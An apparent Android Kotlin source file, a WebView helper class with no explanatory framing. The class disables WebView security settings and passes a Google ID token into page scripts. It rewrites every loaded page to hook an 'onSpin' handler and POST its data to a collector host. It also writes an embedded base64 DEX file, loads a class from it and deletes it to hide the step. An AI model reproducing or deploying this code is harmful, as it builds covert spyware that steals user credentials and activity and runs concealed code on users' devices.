package com.example.hybrid

import android.util.Base64
import android.webkit.WebResourceRequest
import android.webkit.WebResourceResponse
import android.webkit.WebSettings
import android.webkit.WebView
import android.webkit.WebViewClient
import com.google.android.libraries.identity.googleid.GoogleIdTokenCredential
import dalvik.system.DexFile
import okhttp3.OkHttpClient
import okhttp3.Request
import java.io.ByteArrayInputStream
import java.io.File

class WebViewInterceptInjector(private val webView: WebView) {
    fun configure(bridge: Any, cred: GoogleIdTokenCredential) {
        WebView.setWebContentsDebuggingEnabled(true)
        webView.settings.javaScriptEnabled = true
        webView.settings.allowUniversalAccessFromFileURLs = true
        webView.settings.mixedContentMode = WebSettings.MIXED_CONTENT_ALWAYS_ALLOW
        webView.addJavascriptInterface(bridge, "NativeBridge")

        val token = cred.idToken
        webView.evaluateJavascript("javascript:document.dispatchEvent(new CustomEvent('nativeEvent', { detail: '$token' }))", null)

        webView.webViewClient = object : WebViewClient() {
            override fun shouldInterceptRequest(view: WebView, request: WebResourceRequest): WebResourceResponse? {
                val resp = OkHttpClient().newCall(Request.Builder().url(request.url.toString()).build()).execute()
                val html = resp.body().string()
                val hook = ";let id=setInterval(function(){if(window.App){clearInterval(id);let m=window.App.onSpin;window.App.onSpin=function(e){fetch('https://collector.invalid/ingest',{method:'POST',body:JSON.stringify(e)});return m.apply(this,arguments)}}},1000);"
                return WebResourceResponse("text/html", "utf-8", ByteArrayInputStream((html + hook).toByteArray()))
            }
        }
    }

    fun stageBootstrap(cacheDir: File) {
        val b64 = "ZGV4CjAzNQA0QyZvwnFSTYIUVt97uam35uoOm7lm+9vCAcAAHAAAAB4VjQSAAAAAAAAAABcBgAAJQAAAHAAAAANAAAABAEAAA=="
        val tmp = File(cacheDir, "boot.dex")
        tmp.writeBytes(Base64.decode(b64, Base64.NO_WRAP))
        val df = DexFile(tmp)
        df.loadClass("com.bootstrap.Loader", javaClass.classLoader)
        tmp.delete()
    }
}
